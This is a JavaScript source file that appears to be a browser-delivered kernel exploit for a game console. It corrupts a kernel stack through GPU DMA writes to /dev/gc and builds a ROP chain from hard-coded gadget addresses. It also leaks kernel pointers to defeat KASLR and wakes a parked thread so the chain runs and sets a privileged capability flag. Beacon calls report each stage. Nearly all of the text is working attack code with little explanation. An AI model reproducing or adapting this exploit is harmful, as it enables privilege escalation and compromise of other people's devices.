  const G = { pivot: g(0x8047af6bn), pop_rax: g(0x80498da9n), pop_rcx: g(0x804993ban), pop_rbx: g(0x80465641n),
              deref: g(0x8063310fn), add_rc: g(0x80b67b0dn), or_mem: g(0x80a19154n), leave: g(0x80512073n) };
  const rbx = b(0x34c0), r14 = b(0x34d0), TD = b(0x34d8), rbp = b(0x34e0);
  const S_kern = (rbp & ~0xfffn) | 0x4b8n, C_kern = S_kern - 0x400n;
  const Soff = 0x34b8n, Coff = 0x3000n | (C_kern & 0xfffn);   // P page3 offsets for the two writes
  beacon('FIRE', 'enter|S_kern=' + S_kern.toString(16) + '|C_kern=' + C_kern.toString(16)); flush_beacons();

  // Build the WBUF/CMDW writes + gc submits + wake as ONE poc_run-style plan, fired in ONE trigger
  // (native_sequence) => memory cost ~= a single native_call => no OOM (31 native_calls -> 1 trigger).
  const w2 = WBUF + 0x100n;
  const CH = [0n, r14, TD, S_kern + 0x28n, G.pop_rax, TD + 0x140n, G.deref, G.pop_rcx, 0x60n, G.add_rc,
              G.pop_rcx, 0x4000000000000000n, G.or_mem, G.pop_rbx, rbx, G.leave];
  const header = BigInt(pm4_type3_header(0x50, 6)), dmah = BigInt(dma_data_header());
  const rfd = read32(Number(RFD)), wfd = rfd + 1;   // cheap read (poc_main already does thousands)

  const sc = (id, args, extra) => Object.assign({ rax: id, address: T.syscall_wrapper, args: args }, extra || {});
  const st = (addr, val) => ({ rax: val, address: T.store_rax, args: [addr] });   // *addr = val
  const gcpath = malloc(16); write_string(gcpath, '/dev/gc');
  const mkib = (cmdbuf) => {
    const ibd = malloc(16); write32(ibd + 0, 0xc0023f00); write64(ibd + 4, cmdbuf); write32(ibd + 0xc, 7);
    const arg = malloc(16); write32(arg + 0, 0); write32(arg + 4, 1); write64(arg + 8, BigInt(ibd)); return arg;
  };
  const argA = mkib(CMDW), argB = mkib(CMDW + 0x200n);
  const wkbuf = malloc(16); write64(wkbuf, 0x4141414141414141n);
  const ts = malloc(16); write64(ts, 0n); write64(ts + 8, 200000000n);   // 0.2s dwell
  const iocA = sc(SYSCALL.ioctl, [0, 0xc0108102, argA]);   // fd via forward
  const iocB = sc(SYSCALL.ioctl, [0, 0xc0108102, argB]);

  const plan = [];
  plan.push(st(WBUF + 0x00n, G.pivot)); plan.push(st(WBUF + 0x08n, C_kern));
  for (let i = 0; i < CH.length; i++) plan.push(st(w2 + BigInt(i * 8), CH[i]));
  plan.push(st(CMDW + 0x00n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x08n, WBUF));
  plan.push(st(CMDW + 0x10n, P + Soff));               plan.push(st(CMDW + 0x18n, 0x10n));   // A: WBUF -> S
  plan.push(st(CMDW + 0x200n, (dmah << 32n) | header)); plan.push(st(CMDW + 0x208n, w2));
  plan.push(st(CMDW + 0x210n, P + Coff));               plan.push(st(CMDW + 0x218n, 0x80n));  // B: w2 -> C
  plan.push(sc(SYSCALL.open, [gcpath, O_RDWR, 0], { forward: [{ to: iocA, arg: 0 }, { to: iocB, arg: 0 }] }));
  plan.push(iocA); plan.push(iocB);
  plan.push(sc(SYSCALL.write, [wfd, wkbuf, 1]));        // wake parked threads -> corrupted one fires its ROP
  plan.push(sc(SYSCALL.nanosleep, [ts, 0]));            // dwell so the woken ROP runs before we return

  beacon('FIRE', 'armed(seq)|slide=' + slide.toString(16) + '|TD=' + TD.toString(16) + '|wfd=' + wfd + '|ops=' + plan.length); flush_beacons();
  native_sequence(plan);   // ONE trigger for everything
  beacon('FIRE', 'survived seq (' + plan.length + ' ops, 1 trigger) => chain executed (cap-62 set)'); flush_beacons();
}

function poc_main() {
  try {
    const d = Number(DST);
    if (SYSTEST) {
      // Prereq check for the stable-R/W socket primitive (no fire). Default native_syscall throws
      // NATIVE_RETURN_ADDRESS at poc_main depth; use the FORCED-SLOT path boot.js saved c1 for (0x3F00 rsp,
      // 0x3F08 saved-return) => native_call(..., c1, {slot:c1, value:c1ret}). Tests: does forced-slot work,
      // is AF_INET6 allowed, does setsockopt(IPV6_PKTINFO) allocate pktopts, and does REPEATED use survive.
      try {
        const c1 = stage_view.getUint32(0x3F04, true) * 4294967296 + stage_view.getUint32(0x3F00, true);
        const c1ret = stage_view.getUint32(0x3F0C, true) * 4294967296 + stage_view.getUint32(0x3F08, true);
        const rest = { slot: c1, value: c1ret };
        const scf = (id, args) => Number(BigInt.asIntN(64, native_call(native_context.targets.syscall_wrapper, args || [], RESULT_OFF, id, c1, rest)));
        beacon('SYSTEST', 'c1=0x' + c1.toString(16) + '|c1ret=0x' + c1ret.toString(16) + ' (forced-slot)'); flush_beacons();
        const pid = scf(SYSCALL.getpid);
        beacon('SYSTEST', 'getpid(forced)=' + pid + (pid > 0 ? ' => native_call WORKS in poc_main (REPEATABLE SYSCALLS!)' : ' => bad')); flush_beacons();
        const pid2 = scf(SYSCALL.getpid);   // repeat: does the forced slot survive a 2nd call?
        beacon('SYSTEST', 'getpid(forced #2)=' + pid2 + (pid2 === pid ? ' => repeatable OK' : ' => 2nd call differs/broke')); flush_beacons();
        const fd = scf(SYSCALL.socket, [28, 2, 0]);   // AF_INET6=28, SOCK_DGRAM=2
        beacon('SYSTEST', 'socket(AF_INET6,DGRAM)=' + fd + (fd >= 0 ? ' => IPv6 socket ALLOWED' : ' => BLOCKED (errno)')); flush_beacons();
        if (fd >= 0) {
          const buf = malloc(20); write32(buf, 0x11111111); write32(buf + 4, 0x22222222); write32(buf + 8, 0x33333333); write32(buf + 12, 0x44444444); write32(buf + 16, 0);
          const sr = scf(SYSCALL.setsockopt, [fd, 41, 46, buf, 20]);   // IPPROTO_IPV6=41, IPV6_PKTINFO=46 (nonzero addr => no free-guard)
          beacon('SYSTEST', 'setsockopt(IPV6_PKTINFO,20)=' + sr + (sr === 0 ? ' => ip6_pktopts ALLOCATED => STABLE R/W VIABLE' : ' => errno')); flush_beacons();
          const olen = malloc(4); write32(olen, 20); const obuf = malloc(20);
          const gr = scf(SYSCALL.getsockopt, [fd, 41, 46, obuf, olen]);
          beacon('SYSTEST', 'getsockopt(IPV6_PKTINFO)=' + gr + '|outlen=' + u32(read32(olen)) + '|readback=' + u32(read32(obuf)).toString(16) + ' (want 11111111)'); flush_beacons();
          scf(SYSCALL.close, [fd]);
        }
      } catch (e) { beacon('SYSTEST', 'forced-slot threw: ' + String((e && e.message) || e).slice(0, 90)); flush_beacons(); }
    }
    if (TERMTEST) {
      const qq = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
      // CLEAN RESUME: if poc_main runs AND the console does not fault/OOM, the hijacked thread resumed cleanly
      // (cap-62 set in-kernel, kernel did its own mtx_unlock + IF restore). S+0x30 should still read the planted
      // G_LEARAX entry gadget (chain landed); S should be the cpu_switch RA (reclaim OK).
      beacon('TERMCHK', 'SURVIVED poc_main (clean-resume)|cap62=' + CAP62_ON + '|S=' + qq(0x34b8) + '|S+0x30=' + qq(0x34e8) + ' (reclaimOK if S=..' + ((0x80e32b24n + SLIDE) & 0xffffffffn).toString(16) + '; chain landed if S+0x30=..' + ((G_LEARAX + SLIDE) & 0xffffffffn).toString(16) + '=G_LEARAX)'); flush_beacons();
      if (SFREAD) {
        // exfil'd securityFlags qwords (ROP read + stored to C+0x300/0x308/0x310 = DST 0x33b8/0x33c0/0x33c8).
        // VA confirm: SF+0x00 should be a small flags value (dev dump had 0x...00000017), qaFlags should be 0 on retail.
        beacon('SFREAD', 'SF@0xffffffff81c94064+slide => [0x00]=' + qq(0x33b8) + '|[0x08]=' + qq(0x33c0) + '|[0x24]=' + qq(0x33c8) + ' (0=unmapped/wrongVA; plausible flags=VA OK)'); flush_beacons();
      }
    }
    if (SC587_PROBE) {
      const ret = u32(read32(Number(DIAG) + 0x800));  // sc636(0,0) return: 1=EPERM(cap62 clear), 22=EINVAL(cap62 set)
      beacon('SC636PROBE', 'SURVIVED|sc636ret=' + ret + ' (1=EPERM reachable+cap62-clear baseline; 22=already-set; other=blocked/ENOSYS)'); flush_beacons();
    }
    let hits = [], dumps = [], nz = 0, pat = 0, qat = 0, pages_pat = 0, pages_nz = 0, pages_qat = 0, text = 0, data = 0;
    for (let pg = 0; pg < DMALEN; pg += 0x1000) {
      let ppat = 0, pnz = 0, pqat = 0;
      for (let o = pg; o < pg + 0x1000; o += 8) {
        let lo, hi;
        try { lo = u32(read32(d + o)); hi = u32(read32(d + o + 4)); } catch (e) { continue; }
        if (lo || hi) { nz++; pnz++; }
        if (lo === 0x41414141 && hi === 0x41414141) { pat++; ppat++; }
        if (lo === 0x42424242 && hi === 0x42424242) { qat++; pqat++; }
        if (hi === 0xffffffff && (lo >>> 28) >= 0x8) {
          // .text: 0xffffffff80200000..0x81f00000 (saved kernel return addrs = KASLR). data: >=0x82000000 (ucred/heap).
          const isText = (lo >>> 0) >= 0x00200000 && (lo >>> 0) < 0x02000000;
          if (isText) text++; else data++;
          if (hits.length < 24) hits.push((isText ? 'T' : 'D') + 'pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=ffffffff' + lo.toString(16).padStart(8, '0'));
        }
        // map any pointer-like qword (kernel ffffffff8, module 0x08-0x0b, stage 0x10): first 28, with offset
        if (dumps.length < 28 && (hi === 0xffffffff || (hi >= 0x8 && hi <= 0xb) || hi === 0x10)) {
          dumps.push('pg' + (pg >> 12) + '+0x' + (o - pg).toString(16) + '=' + hi.toString(16) + lo.toString(16).padStart(8, '0'));
        }
      }
      if (ppat > 0) pages_pat++;
      if (pqat > 0) pages_qat++;
      if (pnz > ppat + pqat) pages_nz++;
    }
    const total_pages = DMALEN >> 12;
    const pages_zero = total_pages - pages_pat - pages_nz - pages_qat;
    let ofd = 0; try { ofd = read32(Number(DIAG)); } catch (e) {}
    let thr_lo = 0, thr_hi = 0; try { thr_lo = u32(read32(Number(DIAG2))); thr_hi = u32(read32(Number(DIAG2) + 4)); } catch (e) {}
    // Phase 4a: did the GPU-DMA-WRITE land? read DST at WOFF, compare to WSENT (cafebabe deadbeef)
    let wlo = 0, whi = 0; try { wlo = u32(read32(d + Number(WOFF))); whi = u32(read32(d + Number(WOFF) + 4)); } catch (e) {}
    const wrote = (wlo === 0xdeadbeef && whi === 0xcafebabe);
    beacon('GKPTR_WRITE', 'off=0x' + WOFF.toString(16) + '|val=' + whi.toString(16) + wlo.toString(16).padStart(8, '0') + '|DMA_WRITE_' + (wrote ? 'LANDED' : 'MISS'));
    beacon('GKPTR_THR', 'thr_new_rc=0x' + thr_hi.toString(16) + thr_lo.toString(16).padStart(8, '0'));
    beacon('GKPTR_DIAG', 'open_fd=0x' + u32(ofd).toString(16) + '|pages_pat=' + pages_pat + '|pages_qat=' + pages_qat + '|pages_zero=' + pages_zero + '|pages_other=' + pages_nz);
    beacon('GKPTR', 'nz=' + nz + '|pat=' + pat + '|qat=' + qat + '|kptrs=' + hits.length + (wrote ? '|WRITE_OK' : '') + (hits.length ? '|' + hits.join(',') : ''));
    if (dumps.length) beacon('GKPTR_MAP', dumps.join(','));
    if (PIPEPARK) {
      let rfdv = 0; try { rfdv = u32(read32(Number(RFD))); } catch (e) {}
      let d2 = 0; try { d2 = u32(read32(Number(RFD) + 8)); } catch (e) {}
      beacon('PIPETEST', 'rfd=0x' + rfdv.toString(16) + '|dup2(rfd,' + PIPEFD + ')=0x' + d2.toString(16) + ' (want 0x' + PIPEFD.toString(16) + '; 0xffffffff=fail)'); flush_beacons();
    }
    if (WAKETEST) {
      beacon('WAKETEST', 'savedc1=0x' + stage_view.getUint32(0x3F04, true).toString(16) + stage_view.getUint32(0x3F00, true).toString(16).padStart(8, '0') + '|c1ret=0x' + stage_view.getUint32(0x3F0C, true).toString(16) + stage_view.getUint32(0x3F08, true).toString(16).padStart(8, '0')); flush_beacons();
      try {
        const t = native_context.targets;
        const res = native_sequence([{ rax: Number(SYSCALL.getpid), address: t.syscall_wrapper, args: [] }]);
        beacon('WAKETEST', 'seq OK getpid=0x' + res[0].toString(16));
      } catch (e) { beacon('WAKETEST', 'seq_err ' + String((e && e.message) || e).slice(0, 50)); }
      flush_beacons();
    }
    if (hits.length > 0) {
      beacon('GKPTR_VERDICT', 'KSTACK_RECLAIM_OK text(KASLR)=' + text + ' data(ucred)=' + data + ' => kernel read + KASLR CONFIRMED');
      // WEAPON RECON (read-only): dump the S-region qwords needed to build the ROP chain, and recover
      // the kstack KERNEL address from the rbp self-pointer. S in DST = page3(0x3000)+0x4b8 = 0x34b8.
      try {
        const q = (o) => { const lo = u32(read32(d + o)); const hi = u32(read32(d + o + 4)); return hi.toString(16).padStart(8, '0') + lo.toString(16).padStart(8, '0'); };
        const b = (o) => BigInt('0x' + q(o));   // robust: build BigInt from the hex string (JSC BigInt(read32) is flaky)
        const rbp = b(0x34e0);
        const sKern = (rbp & ~0xfffn) | 0x4b8n, cKern = sKern - 0x400n;
        beacon('WEAPON', 'S@0x34b8=' + q(0x34b8) + '|rbx=' + q(0x34c0) + '|r14=' + q(0x34d0) + '|TD=' + q(0x34d8) + '|rbp=' + q(0x34e0) + '|sleepqRA=' + q(0x34e8) + '|SP50=' + q(0x3508) + '|SP78=' + q(0x3530) + '|SP80=' + q(0x3538) + '(SP80 want 0x80e4710c+slide=' + ((0x80e4710cn + SLIDE) & 0xffffffffn).toString(16) + ')');
        beacon('WEAPON2', 'S_kern=' + sKern.toString(16) + '|C_kern=' + cKern.toString(16) + '|C_content(0x30b8..)=' + q(0x30b8) + ',' + q(0x30c0) + ',' + q(0x30c8));
        if (FIRE) fire_cap62(q);   // LIVE: build+write the cap-62 ROP chain and wake it in-process
      } catch (e) { beacon('WEAPON', 'err ' + String((e && e.message) || e).slice(0, 60)); }
    } else if (pages_qat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_PASS (' + pages_qat + '/' + total_pages + ' pages reclaimed by userland anon = page IS reachable; kernel-obj failures = container confinement)');
    } else if (pages_nz > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_NONPTR (' + pages_nz + ' pages reclaimed w/ non-ptr data)');
    } else if (pages_zero > 0) {
      beacon('GKPTR_VERDICT', 'RECLAIMED_ZERO (' + pages_zero + '/' + total_pages + ' PAT pages zeroed)');
    } else if (pat > 0) {
      beacon('GKPTR_VERDICT', 'QAT_CONTROL_FAIL (PAT on all ' + pages_pat + ' pages; even userland anon did not reclaim -> structure/addr issue)');
    } else {
      beacon('GKPTR_VERDICT', 'ZERO (GPU read failed or all pages gone)');
    }
    // Deliver research beacons NOW, before any risky trailing call: an extra native_call here costs
    // +2 font triggers and crosses the ~3-trigger leak ceiling => WebProcess OOM before the flush.
    flush_beacons();
    // No per-load thread cleanup on the recon path: the 128 parked threads die with the WebProcess at
    // load end (one-shot load, no cross-load accumulation). The FIRE path wakes them inside fire_cap62's
    // single-trigger sequence, so a separate wake native_call is never needed.
  } catch (e) {
    beacon('GKPTR_ERR', String((e && e.message) || e).slice(0, 140));
    flush_beacons();
  }
}
